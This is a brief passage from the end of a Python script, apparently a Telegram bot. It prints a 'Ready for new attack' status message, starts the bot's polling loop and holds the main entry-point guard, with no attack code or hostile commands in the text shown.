        print("✅ Status: Ready for new attack")
    
    application.run_polling()

if __name__ == '__main__':
    main()